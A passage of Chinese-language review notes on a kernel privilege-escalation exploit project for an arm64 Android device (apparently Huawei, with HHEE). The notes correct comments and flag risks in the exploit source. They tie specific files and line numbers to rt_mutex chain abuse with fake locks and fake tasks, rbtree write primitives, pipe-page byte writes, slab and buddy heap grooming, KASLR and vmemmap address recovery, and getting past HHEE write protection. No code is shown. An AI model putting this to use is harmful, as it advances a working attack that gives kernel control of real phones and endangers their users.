3. **`memcg_kmem_enabled_key` 在设备上是否被点亮**（`memcontrol.h:1279-1282`）。
   这一条**只影响真正进 slab 的分配**（`mm_struct`、640B 的 pipe bufs 等）；
   10240B 的 `F_SETPIPE_SZ` bufs 走 `kmalloc_large()`→`alloc_pages()`，**不经过 `slab_alloc`，
   因此不受 memcg 子 cache 影响**（见 3a 的 F 节）。需要 `/proc/slabinfo` 看是否出现
   `:A-00000896` / `:A-00001024` 之类的子 cache 名。
4. **`memstart_addr` 在设备上的实际值与 `ARM64_MEMSTART_ALIGN`**（`init.c:674-677`）。
   `ARM64_MEMSTART_ALIGN` 在本树未 grep 到定义位置（应来自 `arch/arm64/include/asm/memory.h`
   的 `CONFIG_ARM64_VA_BITS` 相关常量），未展开核对。
5. **`struct task_struct` / `mm_struct` 的设备实际字段偏移**（`task->pid = 0x5F8`、`mm->owner = 0x328`
   等）。已通过 `notes/PLAN-VMEMMAP-PIPE-LEAK.md:78-90` 的 `Image-hma` 反汇编交叉印证
   （`work/ota/Image-hma.kallsyms` 也在），但本轮未重新反汇编确认。

---

## 对 exploit 代码的具体影响

### A. 必须改注释（结论不变、理由错）

| 位置 | 现注释 | 应改成 |
|---|---|---|
| `exploit/src/glstage.c:51-55` | "device randomises the memory layout (**CONFIG_RANDOMIZE_MEMORY**) so a device build must obtain them at run time" | "device randomises **`memstart_addr`** via `CONFIG_RANDOMIZE_BASE` + `memstart_offset_seed`（`arch/arm64/kernel/kaslr.c:129`、`arch/arm64/mm/init.c:659-679`）；arm64 无 `CONFIG_RANDOMIZE_MEMORY`。且 `virt_to_page()`（`memory.h:335`）与 `pfn_to_page()`（`memory_model.h:54`）只在 `memstart_addr==0` 时等价——设备上必须用运行期 `memstart_addr` 算 `vmemmap + pfn`，不能硬套 `GL_BZ_VMEMMAP \| (off>>6)`" |
| `exploit/tools/rb_probe2.c:3-5` | "ownerless 让链从 [11] 早退（所以 dequeue 不跑）" | "`[7]` 的 `rt_mutex_dequeue()`（`rtmutex.c:681`）在 `[9]` ownerless 早退（`:718`）**之前**；会跳掉 dequeue 的是 `requeue=false` 分支（`:586-591` → `:630-671`），它另有一个 ownerless 早退在 `:641`" |
| `exploit/tools/rb_write.c:11-16` | 只列"主写 + `parent->rb_right = child`" | 加两条：(1) `pc & ~3 == 0` 时附带写落到 `root->rb_node`（`rbtree_augmented.h:142-143`）；(2) `leftmost && node == *leftmost` 时**还有第三笔写** `*leftmost = rb_next(node)`（`:172-173`） |
| `exploit/include/glstage.h:85` / 全项目 `[3']` 引用 | 用 `[3']` 当源码标记 | 本树无 `[3']`；改成 "`[3]` 的早退条件集（`rtmutex.c:535/542/554/562/586`）" |
| `notes/EVIDENCE.md:129-134` | "`rt_mutex_adjust_prio_chain` 内**只有一个** `brk #0x800`" | 源码侧 `grep -n "BUG_ON" rtmutex*.{c,h}` 只有 `rtmutex_common.h:69` 一处；但 `[7]`→`[11]` 的 `rb_erase`/`____rb_erase_color` 会**间接**走到很多崩溃点，反汇编里"只有一个 brk"只对该函数的**直接**指令成立，别当"只有一处会崩"用 |
| `notes/PLAN-VMEMMAP-PIPE-LEAK.md:96,273-275` | "`uuid[8]` 恒 0 ⇒ 走 generate_random_uuid" / "`if(!uuid[8])` 不会触发" | 前者针对"未改 `random_table` 时的真 `sysctl_bootid`"；后者只对 `mm->owner` 这个目标成立。**oracle 目标换成任意地址时，`target+8` 的首字节必须非 0**，否则内核会往目标写 16 字节随机数（`random.c:2145-2146`） |
| `exploit/tools/mm_reclaim_probe.c:1494-1503` | "unfreeze_partials() 就会 discard" | 补一句：`unfreeze_partials()` 同样受 `n->nr_partial >= s->min_partial` 约束（`mm/slub.c:2430`）；只有 `__kmem_cache_shrink()`（`:4336-4390`）完全绕过 |
| `exploit/tools/ghostlock.c:4172` | "`shrink` is mode 0200" | 实为 `0600`（`mm/slub.c:5353-5355` 的 `SLAB_ATTR`）；"uid 2000 用不了"的结论不变 |
| `notes/PLAN-VMEMMAP-PIPE-LEAK.md:175-178` | "`fs/pipe.c:129-143,690-705` 会把页还 buddy" | 机制细化：`anon_pipe_buf_release` 在 `page_count==1 && !tmp_page` 时**不** `put_page`，而是存进 `tmp_page`；但 `free_pipe_info` 随后 `__free_page(pipe->tmp_page)`（`pipe.c:701-702`）。结论（不能关 pipe）不变 |

### B. 逻辑依赖这些断言的代码点

| 代码 | 依赖的断言 | 风险 |
|---|---|---|
| `exploit/src/glstage.c:300-309`（fake lock 的 `waiters.rb_leftmost = out->waiter`、`owner = 0`） | 1b ownerless 早退 + 2b `BUG_ON(w->lock != lock)` | 若 `rb_erase` 的 `leftmost` 那一笔把 `lock+0x10` 改成 `rb_next()`，后续 `[7]` 的 `rt_mutex_enqueue`/`[9]` 的 `rt_mutex_top_waiter` 会用已被改写的 `leftmost` ⇒ **建议 stamp 时让 `node != *leftmost`**（即不要三处字段都指向同一 waiter） |
| `exploit/src/glstage.c:394-397`（`major_prio/major_only/qos/vip_prio` 四个 stamp） | 未能核实项 1（`is_hw_futex_pi_enabled()`） | 若运行期 true，`waiter_equal()` 比较 `qos+vip_prio+major_only+prio`（`hw_pi.h:194-200`）；若 false，`rt_prio(prio)` 为真时 `hw_rt_mutex_waiter_equal` 直接返回 `-1`（`hw_pi.h:246-252`）⇒ 落到 `left->prio != right->prio`（`rtmutex.c:273`）。**两条路径要的 stamp 值不同**，当前注释只写了 "qos: keeps waiter_equal() from short-circuiting"，没区分 |
| `exploit/src/glstage.c:74-80` `bz_pg()` | 第 7 条 | **撤回原误判**：`virt_to_page` 与 `pfn_to_page` 恒等价（`memstart_addr` 恒 1 GiB 对齐），`bz_pg()` 的形状对 `VA_BITS=39` 的内核**是安全的**。真正要确认的只有"设备 `VA_BITS` 是否也是 39"（本树 `config:622` 是）。**这条不再是优先项。** |
| `exploit/src/glstage.c:120-158` `gl_bytezero()` | 3b merge 分支 | 三段 `write` 依赖 `nrbufs` 递增与 `chars=off` 精确；若 pipe 是 packetized（`O_DIRECT`）或 `buf->ops` 被 `pipe_buf_mark_unmergeable` 改过，第 4 步会走 append 而不是 merge ⇒ 目标页不被写。建议在 `gl_bytezero_init()` 里断言 pipe 非 `O_DIRECT` |
| `exploit/src/glstage.c:339-357`（`GL_SCHED_CAPTURE` 的 fake task） | 1c 的 4 个早退条件 | fake task 的 `pi_top_task`、`cpu`、`sched_class`、`prio`、`normal_prio` 都必须自洽；`cpu` 非法会让 `cpu_rq()`（`sched.h:1062`）越界读，`p->pi_top_task == pi_task` 会让 `setprio` 直接返回不写 `sched_class` |
| `exploit/tools/ghostlock.c:4651-4690`（写 `hkip_*_root_bits` 位） | 4a 的 HHEE 分支 | QEMU（无 HHEE）可直写；真机（HHEE 在跑）ROWM 保护下直写会陷入 ⇒ 必须走 `gl_bytezero` 的字节写或改 pid |
| `exploit/tools/ghostlock.c:4168-4190`（`GL_NO_SHRINK` 路径） | 6b `cpu_partial=13`（mm_struct） | 成立（`mm_struct` 是真正的 slab cache）。**注意 10240B 的 pipe bufs 不走 slab，本节 partial 链的整套推理对它不适用**（见 3a） |
| `exploit/tools/ghostlock.c` 的 S2 几何（`s2_verify_and_arm`、`g_s2_cand[1] = g_s2_cand[0] + 0x4000`） | **第 3 条（已判不成立）** | **最需要复查的一处。** 现行注释已改成 "order-2"（`ghostlock.c:218-238,420-433,578-587`，工作区未提交改动），但 `+0x4000` 的"同块上下半"语义来自错的 order-3 前提；order-2 下这两个地址是**两个独立 buddy 块**。`s2v-r16.log:1296` 仍是 `S2-VERIFY-FAIL` |
| `exploit/tools/mm_reclaim_probe.c:1259-1275`（pin 单 CPU 的推理） | 6a `was_frozen` 早退 | 成立 |
| `exploit/src/geom.c:41` `MAX_POLLFDS 30` | 8a `N_STACK_PPS` | 成立（`poll.h:23` + `select.c:925`） |
| `notes/OPEN-PROBLEMS.md:166-172`（必须 `close(/proc/pid/mem)` 才能释放 mm） | 8b `mmgrab` | 成立 |

### C. 建议的下一步（只读可控）

1. 反汇编设备 `Image-hma` 的 `rt_mutex_setprio`，确认它是否被 LTO 内联进
   `rt_mutex_adjust_prio_chain`（本树 `CONFIG_LTO=y`/`CONFIG_LTO_CLANG=y`，`config:329/332`），
   以及 fake task 需要的 `cpu`/`pi_top_task` 偏移。
2. **（已由 lead 在代码侧修正，本轮只需后悔药）** `kmalloc-16k` 这个 cache 不存在：
   `grep -c "kmalloc-16k" work/logs/diag-slabgeom.log` = **0**，guest `/proc/slabinfo` 最大只有
   `kmalloc-8k`（`diag-slabgeom.log:996-999`）。10240B 的 pipe bufs 是 **order-2 整页分配**。
   剩余工作不是"确认 cache 是否被 memcg 接管"，而是**弄清为什么 order-2 视图下 S2 命中仍为 0**
   （`s2v-r16.log:1296` `S2-VERIFY-FAIL`）——建议先用 redirect+readback 打印候选地址上
   **到底是什么对象**，而不是继续调 groom 参数。
3. 从设备 `dmesg` 取 `memstart_addr` 侧的证据（`Memory:`/`vmemmap :` 行，`arch/arm64/mm/init.c:927`
   会打印 `vmemmap : 0x… - 0x…`），据此验证 `GL_BZ_VMEMMAP` 的实际可用值。
